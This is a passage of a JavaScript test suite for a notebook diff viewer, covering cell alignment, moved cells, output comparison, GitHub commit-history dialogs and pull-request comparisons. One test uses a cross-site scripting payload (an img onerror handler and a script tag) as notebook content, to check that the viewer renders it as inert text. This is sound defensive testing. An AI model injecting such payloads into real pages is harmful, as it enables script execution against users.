  assert(paired(diff.diffCells(words.map((t, i) => withId('x' + i, t)), words.map((t, i) => withId('y' + i, t)))) === 'same 1/1, same 2/2, same 3/3, same 4/4', 'new ids');
  assert(paired(diff.diffCells([withId('d', 'one(1)'), withId('d', 'two[2]')], [withId('d', 'two[2]'), withId('e', 'five{5}')])) === 'removed 1/-, same 2/1, added -/2', 'an id used twice');
  assert(paired(diff.diffCells([withId('a', 'x = 1')], [withId('a', 'x = 1', 'markdown')])) === 'removed 1/-, added -/1', 'type changed');
});

test('diff engine: a moved cell is one change, by its text too, unless the text is short or repeated', () => {
  const cells = ['import pandas as pd', 'df = pd.read_csv("a.csv")', 'df.describe()', 'df.plot(kind="bar")'].map(t => dcell('code', t));
  const [p, q, r, s] = cells;
  const d = diff.diffCells(cells, [p, r, s, q]);
  assert(paired(d) === 'same 1/1, same 3/2, same 4/3, moved 2/4', paired(d));
  assert(diff.summarize(d).moved === 1 && d[3].lines.every(l => l.t === 'eq'), d[3]);
  const twice = diff.diffCells([p, q, r, s, q], [p, r, s, q, q]);
  assert(!diff.summarize(twice).moved, paired(twice));
});

test('diff engine: every cell of both notebooks is accounted for exactly once, in order', () => {
  let seed = 11;
  const pick = n => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return (seed >> 8) % n; };
  const words = ['load', 'plot', 'x', 'df', 'model', 'print(1)', 'plt.show()', '', 'a = 1'];
  const some = () => ({ ...dcell(pick(4) ? 'code' : 'markdown', Array.from({ length: pick(4) }, () => words[pick(words.length)] + (pick(2) ? ` ${pick(30)}` : '')).join('\n')), id: pick(3) ? 'i' + pick(25) : undefined });
  const rising = list => list.every((v, i) => !i || list[i - 1] < v);
  for (let round = 0; round < 1500; round++) {
    const a = Array.from({ length: pick(14) }, some), b = a.map(c => ({ ...c }));
    for (let k = pick(7); k > 0; k--) {
      const at = pick(b.length + 1), what = pick(4);
      if (what === 0) b.splice(at, 1);
      else if (what === 1) b.splice(at, 0, some());
      else if (what === 2 && b[at]) b[at] = { ...b[at], source: [b[at].source[0] + '\nz'] };
      else { const [m] = b.splice(at, 1); if (m) b.splice(pick(b.length + 1), 0, m); }
    }
    const d = diff.diffCells(a, b), left = d.filter(e => e.a).map(e => e.a.index), right = d.filter(e => e.b).map(e => e.b.index);
    assert(new Set(left).size === a.length && left.length === a.length && right.length === b.length && rising(right) && rising(d.filter(e => e.a && e.kind !== 'moved').map(e => e.a.index)), { a, b, d: paired(d) });
    assert(diff.diffCells(a, a.map(c => ({ ...c }))).every(e => e.kind === 'same'), { itself: a });
  }
});

test('compare: a moved cell is one entry that says where it was, with its edits', () => {
  const base = [withId('a', 'import pandas as pd'), withId('b', 'df = pd.read_csv("a.csv")\ndf.head()'), withId('c', 'df.describe()'), withId('d', 'df.plot(kind="bar")')];
  const next = [base[0], base[2], base[3], withId('b', 'df = pd.read_csv("b.csv")\ndf.head()')];
  return run({ hash: CMP, raw: u => ({ body: JSON.stringify(nb(/\/oldref\//.test(u) ? base : next)) }), settle: 300 }, async ({ page }) => {
    const r = await page.evaluate(() => ({ sum: document.querySelector('#d-summary').textContent, head: [...document.querySelectorAll('.dcell-head')].map(h => [...h.children].map(c => c.textContent).join('|')), del: document.querySelector('.dline.del .dtext').textContent }));
    assert(/^1 moved \(3 unchanged\)/.test(r.sum) && r.head.length === 1 && r.head[0] === 'Moved and modified|Code cell|was cell 2, now cell 4' && r.del.includes('a.csv'), r);
    await page.click('#d-split');
    await page.click('#d-next');
    assert(await page.evaluate(() => document.querySelector('#d-pos').textContent === 'Change 1 of 1' && !!document.querySelector('.dcell-moved .dsplit')), 'side by side');
    const [download] = await Promise.all([page.waitForEvent('download'), page.click('#d-export-html')]);
    assert(/Moved and modified/.test(fs.readFileSync(await download.path(), 'utf8')), 'the exported diff lost the moved cell');
    await page.evaluate(fs.readFileSync(require.resolve('axe-core/axe.min.js'), 'utf8'));
    const v = await page.evaluate(async () => (await axe.run('.dcell-head', { runOnly: ['wcag2a', 'wcag2aa'] })).violations.map(x => x.id));
    assert(!v.length, v);
  });
});

test('diff engine: changed words are marked only on similar lines', () => {
  const w = diff.diffWords('x = np.arange(10)', 'x = np.arange(20)');
  assert(w.old.filter(p => p.t === 'chg').map(p => p.text).join() === '10' && w.new.filter(p => p.t === 'chg').map(p => p.text).join() === '20', w);
  const similar = diff.diffLines('keep\nresult = foo(a, b)\nend', 'keep\nresult = foo(a, c, d)\nend').filter(l => l.parts);
  assert(similar.length === 2, similar);
  assert(!diff.diffLines('totally different', 'nothing alike here').some(l => l.parts), 'unrelated lines should not be word-marked');
});

test('diff engine: output text and images are compared, execution counts are not', () => {
  const out = text => [{ output_type: 'stream', name: 'stdout', text: [text] }];
  const a = dcell('code', 'p', out('hello\n')), b = dcell('code', 'p', out('bye\n'));
  b.execution_count = 7;
  const [e] = diff.diffCells([a], [b]);
  assert(e.kind === 'same' && e.outputsChanged && e.outputLines.some(l => l.t === 'add' && l.text === 'bye'), e);
  const img = d => dcell('code', 'q', [{ output_type: 'display_data', data: { 'image/png': d } }]);
  assert(diff.diffCells([img('AAAA')], [img('BBBB')])[0].outputsChanged, 'a different image is a changed output');
  assert(!diff.diffCells([img('AAAA')], [img('AAAA')])[0].outputsChanged, 'the same image is not a change');
});

test('diff engine: unchanged plots do not stay in memory, changed ones do', () => {
  const img = d => dcell('code', 'q', [{ output_type: 'display_data', data: { 'image/png': d } }]);
  const [same] = diff.diffCells([img('AAAA')], [img('AAAA')]);
  assert(same.kind === 'same' && !same.outputsChanged && same.a.images.length === 0 && same.b.images.length === 0, 'an unchanged plot should not be kept');
  const [changed] = diff.diffCells([img('AAAA')], [img('BBBB')]);
  assert(changed.outputsChanged && changed.a.images.length === 1 && changed.b.images.length === 1, 'a changed plot is kept for the view');
});

test('diff engine: thousands of cells stay fast and mostly aligned', () => {
  const a = Array.from({ length: 4000 }, (_, i) => dcell('code', 'line ' + i)), b = a.map((c, i) => (i % 40 === 0 ? dcell('code', 'other ' + i) : c));
  const t0 = Date.now();
  const s = diff.summarize(diff.diffCells(a, b));
  assert(Date.now() - t0 < 2000 && s.same >= 3800, { s, ms: Date.now() - t0 });
});

const oldNb = nb([md('# Title\n\nIntro'), code('import numpy as np\nx = np.arange(10)\nprint(x)', [{ output_type: 'stream', name: 'stdout', text: ['[0 1 2]\n'] }]), md('old note'), code('keep')]);
const newNb = nb([md('# Title\n\nIntro, updated'), code('import numpy as np\nx = np.arange(20)\nprint(x)\nprint(x.sum())', [{ output_type: 'stream', name: 'stdout', text: ['[0 1 2 3]\n6\n'] }]), code('brand new cell'), code('keep')]);
const byRef = u => ({ body: JSON.stringify(/\/oldref\//.test(u) ? oldNb : newNb) });
const CMP = '#/compare/github/o/r/oldref...newref/dir/nb.ipynb';

test('compare (GitHub): summary, both layouts, outputs toggle, unchanged cells and change navigation', () => run({ hash: CMP, raw: byRef, settle: 400 }, async ({ page }) => {
  const sum = await page.evaluate(() => ({ text: document.querySelector('#d-summary').textContent, unified: !!document.querySelector('.dunified') && !document.querySelector('.dsplit'), order: [...document.querySelectorAll('.toolbar button')].slice(0, 2).map(b => b.textContent), pressed: document.querySelector('#d-unified').getAttribute('aria-pressed'), changes: document.querySelectorAll('[data-change]').length }));
  assert(/2 modified, 1 added, 1 removed \(1 unchanged\)/.test(sum.text) && sum.unified && sum.changes === 4 && sum.pressed === 'true' && sum.order.join('|') === 'Unified|Side by side', sum);
  const del = await page.evaluate(() => [...document.querySelectorAll('.dline.del .dtext')].map(n => n.textContent));
  assert(del.includes('x = np.arange(10)') && del.includes('Intro'), del);
  await page.click('#d-split');
  assert(await page.evaluate(() => !!document.querySelector('.dsplit') && !document.querySelector('.dunified') && localStorage.getItem('nbv.diffLayout') === '"split"'), 'side by side layout');
  await page.click('#d-unified');
  assert(await page.evaluate(() => !!document.querySelector('.dunified') && localStorage.getItem('nbv.diffLayout') === '"unified"'), 'back to unified');
  assert(!(await page.$('.dout-label')), 'outputs shown too early');
  await page.click('#d-outputs');
  assert(await page.evaluate(() => document.querySelectorAll('.dout-label').length === 1 && !!document.querySelector('.dline.add .dtext')), 'output diff missing');
  await page.click('#d-expand');
  await page.waitForTimeout(100);
  assert(await page.evaluate(() => document.querySelector('.dgroup .dsame-text').textContent === 'keep'), 'unchanged cell text');
  await page.click('#d-next'); await page.click('#d-next');
  assert(await page.evaluate(() => document.querySelector('#d-pos').textContent === 'Change 2 of 4'), 'navigation position');
  await page.click('#d-prev');
  assert(await page.evaluate(() => document.querySelector('#d-pos').textContent === 'Change 1 of 4' && document.activeElement.dataset.change === '1'), 'previous change');
}));

test('compare: opens unified on any screen size, and remembers a chosen side-by-side layout', async () => {
  for (const viewport of [{ width: 1400, height: 800 }, { width: 360, height: 800 }]) {
    await run({ hash: CMP, raw: byRef, viewport, settle: 300 }, async ({ page }) => {
      assert(await page.evaluate(() => !!document.querySelector('.dunified') && !document.querySelector('.dsplit')), { viewport });
    });
  }
  await run({ hash: CMP, raw: byRef, init: `localStorage.setItem('nbv.diffLayout', '"split"')`, settle: 300 }, async ({ page }) => {
    assert(await page.evaluate(() => !!document.querySelector('.dsplit')), 'saved side-by-side choice ignored');
  });
});

test('compare: long lines wrap (no per-line scrolling), lines are numbered, and side by side uses the page width', () => run({
  hash: CMP, settle: 400, viewport: { width: 1600, height: 900 },
  raw: u => ({ body: JSON.stringify(nb([code('first\n' + 'word '.repeat(300) + (/\/oldref\//.test(u) ? 'old' : 'new') + '\nlast')])) }),
}, async ({ page }) => {
  const unified = await page.evaluate(() => {
    const t = [...document.querySelectorAll('.dline .dtext')].find(n => n.textContent.length > 1000);
    const nums = [...document.querySelectorAll('.dline.eq')][0].querySelectorAll('.dnum');
    return { wraps: t.scrollWidth <= t.clientWidth + 1, tall: t.getBoundingClientRect().height > 40, nums: [...nums].map(n => n.textContent), hidden: [...nums].every(n => n.getAttribute('aria-hidden') === 'true'), width: document.querySelector('.diffview').getBoundingClientRect().width };
  });
  assert(unified.wraps && unified.tall && unified.nums.join(',') === '1,1' && unified.hidden && unified.width <= 1200, unified);
  await page.click('#d-split');
  const split = await page.evaluate(() => {
    const view = document.querySelector('.diffview').getBoundingClientRect().width;
    const cols = [...document.querySelectorAll('.dsplit > .dline')].slice(0, 2).map(n => Math.round(n.getBoundingClientRect().width));
    const t = [...document.querySelectorAll('.dline .dtext')].find(n => n.textContent.length > 1000);
    return { view, cols, wraps: t.scrollWidth <= t.clientWidth + 1, nums: [...document.querySelectorAll('.dsplit > .dline')].slice(0, 2).map(n => n.querySelector('.dnum').textContent) };
  });
  assert(split.view > 1400 && split.cols[0] > 600 && split.cols[1] > 600 && split.wraps && split.nums.join(',') === '1,1', split);
}));

test('compare: changed words are highlighted inside changed lines', () => run({ hash: CMP, raw: byRef, settle: 400 }, async ({ page }) => {
  const r = await page.evaluate(() => ({ del: [...document.querySelectorAll('.dline.del .dw')].map(n => n.textContent), add: [...document.querySelectorAll('.dline.add .dw')].map(n => n.textContent), bg: getComputedStyle(document.querySelector('.dline.add .dw')).backgroundColor }));
  assert(r.del.includes('10') && r.add.includes('20') && r.bg !== 'rgba(0, 0, 0, 0)', r);
}));

test('compare: notebook text is shown as text, never as HTML', () => run({
  hash: CMP, settle: 400,
  raw: u => ({ body: JSON.stringify(/\/oldref\//.test(u) ? nb([md('safe')]) : nb([md('<img src=x onerror="window.__pwn=1"><script>window.__pwn=2</script>'), code('print("<b>x</b>")')])) }),
}, async ({ page }) => {
  const r = await page.evaluate(() => ({ pwn: window.__pwn, imgs: document.querySelectorAll('.diff img, .diff script, .diff b').length, text: document.querySelector('.diff').textContent }));
  assert(r.pwn === undefined && r.imgs === 0 && r.text.includes('<img src=x'), r);
}));

test('compare: a long unchanged run of lines folds and expands', () => run({
  hash: CMP, settle: 400,
  raw: u => ({ body: JSON.stringify(nb([code(Array.from({ length: 40 }, (_, i) => 'line ' + i).join('\n') + (/\/oldref\//.test(u) ? '\nold end' : '\nnew end'))])) }),
}, async ({ page }) => {
  const before = await page.evaluate(() => document.querySelectorAll('.dline').length);
  await page.click('.dfold');
  const after = await page.evaluate(() => document.querySelectorAll('.dline').length);
  assert(before < 25 && after > before + 20, { before, after });
}));

test('compare: a file missing at one version, an unknown ref and a bad link explain themselves', async () => {
  await run({ hash: CMP, raw: u => (/\/oldref\//.test(u) ? { status: 404, body: 'Not Found', type: 'text/plain' } : { body: JSON.stringify(newNb) }), settle: 300 }, async ({ page }) => {
    const s = await state(page);
    assert(/Not found at oldref/.test(s.err) && /dir\/nb\.ipynb/.test(s.errText), s);
  });
  await run({ hash: '#/compare/github/o/r/justone/dir/nb.ipynb', raw: good, settle: 300 }, async ({ page }) => {
    assert((await state(page)).err, 'no message for a link without two refs');
  });
});

test('compare dialog: the file history loads on open, and picking a commit lands on the diff', () => {
  const sha = 'a'.repeat(40);
  return run({
    hash: H, settle: 400,
    raw: u => ({ body: JSON.stringify(u.includes(sha) ? oldNb : newNb) }),
    api: u => (/\/commits\?/.test(u) ? { body: JSON.stringify([{ sha, commit: { message: 'Tidy the intro\n\nlong body', author: { date: '2026-01-02T03:04:05Z' } } }, { sha: 'bad', commit: {} }]) } : null),
  }, async ({ page, requests }) => {
    await page.click('#compare-btn');
    assert(await page.evaluate(() => document.querySelector('#compare-dialog').open), 'dialog did not open');
    await page.fill('#compare-base', 'two words');
    await page.click('#compare-form button[type="submit"]');
    assert(await page.evaluate(() => document.querySelector('#compare-dialog').open && !document.querySelector('#compare-error').hidden), 'bad ref accepted');
    await page.waitForSelector('.commit-item');
    const q = requests.find(u => /\/commits\?/.test(u)) || '';
    assert(/per_page=50/.test(q) && /[?&]page=1/.test(q) && /path=/.test(q), q);
    assert(await page.evaluate(() => document.querySelectorAll('.commit-item').length === 1 && /Tidy the intro/.test(document.querySelector('.commit-item').textContent)), 'commit list');
    assert(await page.evaluate(() => { const b = document.querySelector('#compare-load'); return b.hidden && getComputedStyle(b).display === 'none'; }), 'Load more must be hidden, not merely marked hidden');
    const hint = await page.evaluate(() => { const p = document.querySelector('#compare-rename'); return { hidden: p.hidden, display: getComputedStyle(p).display, text: p.textContent }; });
    assert(!hint.hidden && hint.display !== 'none' && /current path/.test(hint.text) && /rename/.test(hint.text), hint);
    await page.click('.commit-item');
    assert(await page.evaluate(() => document.querySelector('.commit-item').getAttribute('aria-pressed') === 'true'), 'picked commit is not marked');
    await page.click('#compare-form button[type="submit"]');
    await page.waitForSelector('.diffview');
    const r = await page.evaluate(() => ({ hash: decodeURIComponent(location.hash), sum: document.querySelector('#d-summary').textContent }));
    assert(r.hash === `#/compare/github/o/r/${sha}...main/t.ipynb` && /modified/.test(r.sum), r);
  });
});

test('compare dialog: a history row can be diffed against its parent commit', () => {
  const sha = 'a'.repeat(40), parent = 'b'.repeat(40), root = 'c'.repeat(40);
  return run({
    hash: H, settle: 400,
    raw: u => ({ body: JSON.stringify(u.includes(parent) ? oldNb : newNb) }),
    api: u => (/\/commits\?/.test(u) ? { body: JSON.stringify([
      { sha, parents: [{ sha: parent }], commit: { message: 'Tidy the intro', author: { date: '2026-01-02T03:04:05Z' } } },
      { sha: root, parents: [], commit: { message: 'First commit', author: { date: '2026-01-01T03:04:05Z' } } },
    ]) } : null),
  }, async ({ page }) => {
    await page.click('#compare-btn');
    await page.waitForSelector('.commit-item');
    const r = await page.evaluate(() => ({
      rows: document.querySelectorAll('.commit-row').length,
      actions: [...document.querySelectorAll('.commit-diff')].map(d => ({ text: d.textContent, label: d.getAttribute('aria-label') })),
    }));
    assert(r.rows === 2, r);
    assert(r.actions.length === 1 && r.actions[0].text === 'Changes' && /^Compare a{7} with the version before it$/.test(r.actions[0].label), r);
    await page.click('.commit-diff');
    await page.waitForSelector('.diffview');
    const hash = await page.evaluate(() => decodeURIComponent(location.hash));
    assert(hash === `#/compare/github/o/r/${parent}...${sha}/t.ipynb`, hash);
  });
});

test('compare dialog: older commits load a page at a time, to the end of the history', () => {
  const mk = i => ({ sha: i.toString(16).padStart(40, '0'), commit: { message: `v${i}`, author: { date: '2026-01-02T03:04:05Z' } } });
  const first = Array.from({ length: 50 }, (_, i) => mk(i + 1));
  return run({
    hash: H, settle: 400,
    raw: () => ({ body: JSON.stringify(newNb) }),
    api: u => (/\/commits\?/.test(u) ? { body: JSON.stringify(/[?&]page=2/.test(u) ? [mk(51), mk(52)] : first) } : null),
  }, async ({ page, requests }) => {
    await page.click('#compare-btn');
    await page.waitForSelector('.commit-item');
    let r = await page.evaluate(() => ({ n: document.querySelectorAll('.commit-item').length, hidden: document.querySelector('#compare-load').hidden, label: document.querySelector('#compare-load').textContent }));
    assert(r.n === 50 && !r.hidden && /Load more commits/.test(r.label), r);
    assert(await page.evaluate(() => document.querySelector('#compare-rename').hidden), 'the hint must stay hidden while Load more remains');
    await page.click('#compare-load');
    await page.waitForFunction(() => document.querySelectorAll('.commit-item').length === 52);
    r = await page.evaluate(() => {
      const items = [...document.querySelectorAll('.commit-item')];
      return { n: items.length, hidden: document.querySelector('#compare-load').hidden, first: items[0].textContent, last: items[51].textContent };
    });
    assert(r.n === 52 && r.hidden && /v1\b/.test(r.first) && /v52\b/.test(r.last), r);
    assert(await page.evaluate(() => !document.querySelector('#compare-rename').hidden), 'the hint must appear once the whole history has been loaded');
    assert(requests.some(u => /\/commits\?/.test(u) && /[?&]page=2/.test(u)), 'page 2 was not requested');
  });
});

test('compare dialog: a rate-limited history says so and links to GitHub', () => {
  const reset = Math.floor((Date.now() + 4 * 60 * 1000) / 1000);
  return run({
    hash: H, settle: 400,
    raw: () => ({ body: JSON.stringify(newNb) }),
    api: u => (/\/commits\?/.test(u) ? { status: 403, headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(reset) }, body: { message: 'API rate limit exceeded for 1.2.3.4.' } } : null),
  }, async ({ page }) => {
    await page.click('#compare-btn');
    await page.waitForSelector('#compare-error:not([hidden])');
    const r = await page.evaluate(() => {
      const err = document.querySelector('#compare-error');
      const a = err.querySelector('a');
      return { text: err.textContent, href: a && a.getAttribute('href'), target: a && a.target, rel: a && a.rel, note: a && a.textContent, more: document.querySelector('#compare-load').hidden };
    });
    assert(/limit for signed-out requests is used up/.test(r.text) && /resets in about [1-5] min/.test(r.text), r);
    assert(r.href === 'https://github.com/o/r/commits/main/t.ipynb' && r.target === '_blank' && /noopener/.test(r.rel), r);
    assert(/open this file’s history on GitHub/.test(r.note), r);
    assert(r.more && !/Folder browsing/.test(r.text), 'folder copy or a visible Load more leaked into the compare dialog');
  });
});

test('compare dialog: the filter narrows the loaded history by message, author or date', () => {
  const mk = (i, author) => ({ sha: i.toString(16).padStart(40, '0'), commit: { message: `Step ${i}`, author: { name: author, date: '2026-01-02T03:04:05Z' } } });
  const list = Array.from({ length: 30 }, (_, i) => mk(i + 1, i % 2 ? 'Grace Hopper' : 'Ada Lovelace'));
  return run({
    hash: H, settle: 400,
    raw: () => ({ body: JSON.stringify(newNb) }),
    api: u => (/\/commits\?/.test(u) ? { body: JSON.stringify(list) } : null),
  }, async ({ page }) => {
    await page.click('#compare-btn');
    await page.waitForSelector('.commit-item');
    // Rows are the visible unit now: each holds the pick button and, when the commit has a parent, Changes.
    const shown = () => page.evaluate(() => [...document.querySelectorAll('.commit-row')].filter(r => !r.hidden).length);
    const count = () => page.evaluate(() => ({ hidden: document.querySelector('#compare-count').hidden, text: document.querySelector('#compare-count').textContent }));
    assert(await shown() === 30 && (await count()).hidden, 'the whole history should be visible and uncounted');
    await page.fill('#compare-filter', 'ada');
    assert(await shown() === 15, 'author filter');
    const c = await count();
    assert(!c.hidden && /15 of 30 loaded commits match/.test(c.text), c);
    await page.fill('#compare-filter', '2026-01');
    assert(await shown() === 30, 'date filter');
    await page.fill('#compare-filter', 'step 25');
    assert(await shown() === 1, 'message filter');
    await page.fill('#compare-filter', 'no such commit');
    assert(await shown() === 0 && /No loaded commit matches/.test((await count()).text), 'empty filter result');
    await page.fill('#compare-filter', '');
    assert(await shown() === 30 && (await count()).hidden, 'clearing the filter restores the list');
  });
});

test('compare dialog: one click compares the open ref with the repository default branch', () => run({
  hash: '#/github/o/r/blob/dev/t.ipynb', settle: 400,
  raw: () => ({ body: JSON.stringify(newNb) }),
  api: u => (/\/repos\/o\/r$/.test(u.split('?')[0]) ? { body: { default_branch: 'main' } } : null),
}, async ({ page }) => {
  await page.click('#compare-btn');
  await page.waitForSelector('#compare-default:not([hidden])');
  assert((await page.textContent('#compare-default')) === 'Compare with main', 'the shortcut should name the branch');
  await page.click('#compare-default');
  await page.waitForSelector('.diffview');
  const hash = decodeURIComponent(await page.evaluate(() => location.hash));
  assert(hash === '#/compare/github/o/r/main...dev/t.ipynb', hash);
}));

test('compare dialog: a filter loads older pages itself, up to a cap, and says how far it looked', () => {
  const mk = (i, msg) => ({ sha: i.toString(16).padStart(40, '0'), commit: { message: msg, author: { date: '2026-01-02T03:04:05Z' } } });
  const page = Array.from({ length: 50 }, (_, i) => mk(i + 1, `Step ${i + 1}`));
  return run({
    hash: H, settle: 400,
    raw: () => ({ body: JSON.stringify(newNb) }),
    api: u => (/\/commits\?/.test(u) ? { body: JSON.stringify(/[?&]page=3/.test(u) ? [mk(151, 'the odd one out')] : page) } : null),
  }, async ({ page: tab, requests }) => {
    await tab.click('#compare-btn');
    await tab.waitForSelector('.commit-item');
    await tab.fill('#compare-filter', 'odd');
    await tab.waitForFunction(() => document.querySelectorAll('.commit-row:not([hidden])').length === 1, null, { timeout: 15000 });
    const r = await tab.evaluate(() => ({ text: document.querySelector('#compare-count').textContent, hidden: document.querySelector('#compare-count').hidden }));
    assert(!r.hidden && /1 of 101 loaded commits match/.test(r.text), r);
    assert(/Looked through 3 pages/.test(r.text), r);
    assert(requests.some(u => /commits\?/.test(u) && /[?&]page=2/.test(u)) && requests.some(u => /commits\?/.test(u) && /[?&]page=3/.test(u)), 'the filter did not fetch older pages');
  });
});

test('compare: a renamed notebook is followed instead of reported missing', () => {
  const body = JSON.stringify(nb([code('x = 1')]));
  const oldPath = 'old/plot.ipynb', newPath = 'new/plot.ipynb';
  const raw = u => {
    if (/\/oldref\/old\/plot\.ipynb$/.test(u)) return { body };
    if (/\/newref\/(new|old)\/plot\.ipynb$/.test(u)) return { body };
    return { status: 404 };
  };
  const api = u => (/\/compare\/oldref\.\.\.newref$/.test(u)
    ? { body: { files: [{ status: 'renamed', filename: newPath, previous_filename: oldPath }] } }
    : null);
  return run({ hash: `#/compare/github/o/r/oldref...newref/${newPath}`, raw, api, settle: 500 }, async ({ page }) => {
    const r = await page.evaluate(() => ({
      err: !!document.querySelector('.error'),
      note: (document.querySelector('.hint') || {}).textContent || '',
      summary: (document.querySelector('#d-summary') || {}).textContent || '',
    }));
    assert(!r.err, r);
    assert(/Renamed from old\/plot\.ipynb/.test(r.note), r.note);
    assert(/No differences in cell source/.test(r.summary), r.summary);
  });
});

// A repo whose main branch moved on after the pull request started: `start` is the split, `tip` is main now, `head` the
// latest commit of the pull request, which came from a fork.
const START = '1'.repeat(40), TIP = '2'.repeat(40), HEAD = '3'.repeat(40);
const history = {
  [START]: nb([md('intro'), code('x = 1'), code('y = 1')]),
  [TIP]: nb([md('intro, rewritten on main'), code('x = 1'), code('y = 1'), code('added on main')]),
  [HEAD]: nb([md('intro'), code('x = 2'), code('y = 1')]),
};
history.main = history[TIP]; history.fix = history[HEAD];
const rawFrom = (versions, seen = []) => u => {
  const [, ref, path] = new URL(u).pathname.match(/^\/o\/r\/([^/]+)\/(.+)$/).map(decodeURIComponent);
  seen.push(`${ref} ${path}`);
  const v = versions[ref] && (versions[ref].cells ? (path === 'dir/nb.ipynb' && versions[ref]) : versions[ref][path]);
  return v ? { body: JSON.stringify(v) } : { status: 404, body: 'Not Found', type: 'text/plain' };
};
const prInfo = (over = {}) => ({ number: 7, state: 'open', base: { ref: 'main', sha: START, repo: { full_name: 'o/r' } }, head: { ref: 'fix', sha: HEAD, label: 'ana:fix', repo: { full_name: 'ana/r' } }, ...over });
const cmpInfo = (over = {}) => ({ status: 'diverged', merge_base_commit: { sha: START }, total_commits: 1, commits: [{ sha: HEAD }], files: [{ status: 'modified', filename: 'dir/nb.ipynb' }], ...over });
const prApi = ({ pull = { body: prInfo() }, compare = { body: cmpInfo() } } = {}) => u => {
  const p = decodeURIComponent(new URL(u).pathname);
  return p === '/repos/o/r/pulls/7' ? pull : p.startsWith('/repos/o/r/compare/') ? (typeof compare === 'function' ? compare(p.slice('/repos/o/r/compare/'.length)) : compare) : p === '/user' ? { body: { login: 'me' } } : null;
};
const diffPage = page => page.evaluate(() => ({
  err: (document.querySelector('.error-box h1') || {}).textContent || '',
  detail: (document.querySelector('.error-box p') || {}).textContent || '',
  sum: (document.querySelector('#d-summary') || {}).textContent || '',
  labels: (document.querySelector('.dlabels') || {}).textContent || '',
  note: (document.querySelector('.nb-head .hint') || {}).textContent || '',
  links: Object.fromEntries([...document.querySelectorAll('.toolbar a.btn')].map(a => [a.textContent, a.getAttribute('href')])),
}));

test('compare a pull request: only its own changes, from a fork, after the base branch moved on', async () => {
  const seen = [];
  await run({ hash: '#/compare/github/o/r/pull/7/dir/nb.ipynb', raw: rawFrom(history, seen), api: prApi(), waitFor: '.diffview, .error-box', settle: 200 }, async ({ page, requests }) => {
    const r = await diffPage(page);
    assert(/^1 modified \(2 unchanged\)/.test(r.sum), r);
    assert(r.labels === 'main (1111111) to ana:fix (3333333)' && /pull request #7/.test(r.note), r);
    assert(seen.sort().join() === [`${START} dir/nb.ipynb`, `${HEAD} dir/nb.ipynb`].join(), seen);
    assert(requests.filter(u => /api\.github\.com/.test(u)).length === 2, requests);
    assert(requests.some(u => u.endsWith(`/compare/main...${HEAD}`)), 'an open pull request is measured against the branch as it is now');
    assert(r.links['Swap versions'] === `#/compare/github/o/r/${HEAD}...${START}/dir/nb.ipynb` && r.links['Pull request on GitHub'] === 'https://github.com/o/r/pull/7', r.links);
    assert(!Object.keys(r.links).some(t => /Only what changed/.test(t)), r.links);
  });
  // Once merged, main contains the pull request, so the recorded commit is used.
  await run({ hash: '#/compare/github/o/r/pull/7/dir/nb.ipynb', raw: rawFrom(history), api: prApi({ pull: { body: prInfo({ state: 'closed' }) } }), waitFor: '.diffview, .error-box' }, async ({ page, requests }) => {
    assert(/^1 modified/.test((await diffPage(page)).sum) && requests.some(u => u.endsWith(`/compare/${START}...${HEAD}`)), requests);
  });
});

test('compare a pull request: new, deleted and renamed notebooks', async () => {
  const one = nb([code('a'), code('b')]);
  const go = async (path, versions, files, check) => run({
    hash: `#/compare/github/o/r/pull/7/${path}`, raw: rawFrom(versions), api: prApi({ compare: { body: cmpInfo({ files }) } }), waitFor: '.diffview, .error-box', settle: 200,
  }, async ({ page, requests }) => check(await diffPage(page), requests));
  await go('new.ipynb', { [START]: {}, [HEAD]: { 'new.ipynb': one } }, [{ status: 'added', filename: 'new.ipynb' }], r => {
    assert(/^2 added \(0 unchanged\)/.test(r.sum) && /This notebook is new/.test(r.note) && !r.links['Swap versions'], r);
  });
  await go('sub/gone.ipynb', { [START]: { 'sub/gone.ipynb': one }, [HEAD]: {} }, [{ status: 'removed', filename: 'sub/gone.ipynb' }], (r, requests) => {
    assert(/^2 removed \(0 unchanged\)/.test(r.sum) && /This notebook was deleted/.test(r.note), r);
    assert(r.links['Back to notebook'] === `#/github/o/r/blob/${START}/sub/gone.ipynb`, r.links);
    assert(!requests.some(u => /\/branches/.test(u)), 'a commit id is never half of a branch name');
  });
  // GitHub lists at most 300 files, so a new notebook may not be named. At a commit GitHub gave us, a 404 is proof enough.
  await go('new.ipynb', { [START]: {}, [HEAD]: { 'new.ipynb': one } }, [], r => assert(/^2 added/.test(r.sum), r));
  // Either name finds a renamed notebook, rather than calling it new or deleted.
  for (const path of ['new name.ipynb', 'old.ipynb']) {
    await go(encodeURIComponent(path), { [START]: { 'old.ipynb': one }, [HEAD]: { 'new name.ipynb': one } }, [{ status: 'renamed', filename: 'new name.ipynb', previous_filename: 'old.ipynb' }], r => {
      assert(/^No differences in cell source/.test(r.sum) && /Renamed from old\.ipynb/.test(r.note) && /#\/compare\/links\//.test(r.links['Swap versions']), r);
    });
  }
  await go('nowhere.ipynb', { [START]: {}, [HEAD]: {} }, [], r => assert(/Not found at/.test(r.err), r));
  // A version that failed to load for any other reason is an error, not a deletion.
  await run({ hash: '#/compare/github/o/r/pull/7/dir/nb.ipynb', raw: u => (u.includes(HEAD) ? { status: 500 } : rawFrom(history)(u)), api: prApi(), waitFor: '.diffview, .error-box' }, async ({ page }) => {
    const r = await diffPage(page);
    assert(/Request failed \(500\)/.test(r.err) && !r.sum, r);
  });
});

test('compare a pull request: missing, over the request limit, and a sign-in that cannot read pull requests', async () => {
  const hash = '#/compare/github/o/r/pull/7/dir/nb.ipynb', waitFor = '.diffview, .error-box';
  await run({ hash, raw: rawFrom(history), api: prApi({ pull: { status: 404, body: {} } }), waitFor }, async ({ page, requests }) => {
    assert(/Pull request not found/.test((await diffPage(page)).err) && !requests.some(u => /\/compare\//.test(u)), requests);
  });
  await run({ hash, raw: rawFrom(history), api: prApi({ pull: { status: 403, headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(Math.floor(Date.now() / 1000) + 600) }, body: {} } }), waitFor }, async ({ page }) => {
    assert(/rate limit/.test((await diffPage(page)).err));
  });
  const asked = [];
  const viaCommits = over => prApi({ pull: { status: 403, body: {} }, compare: spec => { asked.push(spec); return { body: cmpInfo(over) }; } });
  await run({ hash, init: tokenInit, raw: rawFrom(history), api: viaCommits(), waitFor }, async ({ page }) => {
    const r = await diffPage(page);
    assert(asked.join() === 'HEAD...refs/pull/7/head' && /^1 modified \(2 unchanged\)/.test(r.sum) && /can’t read which branch it targets/.test(r.note), { asked, r });
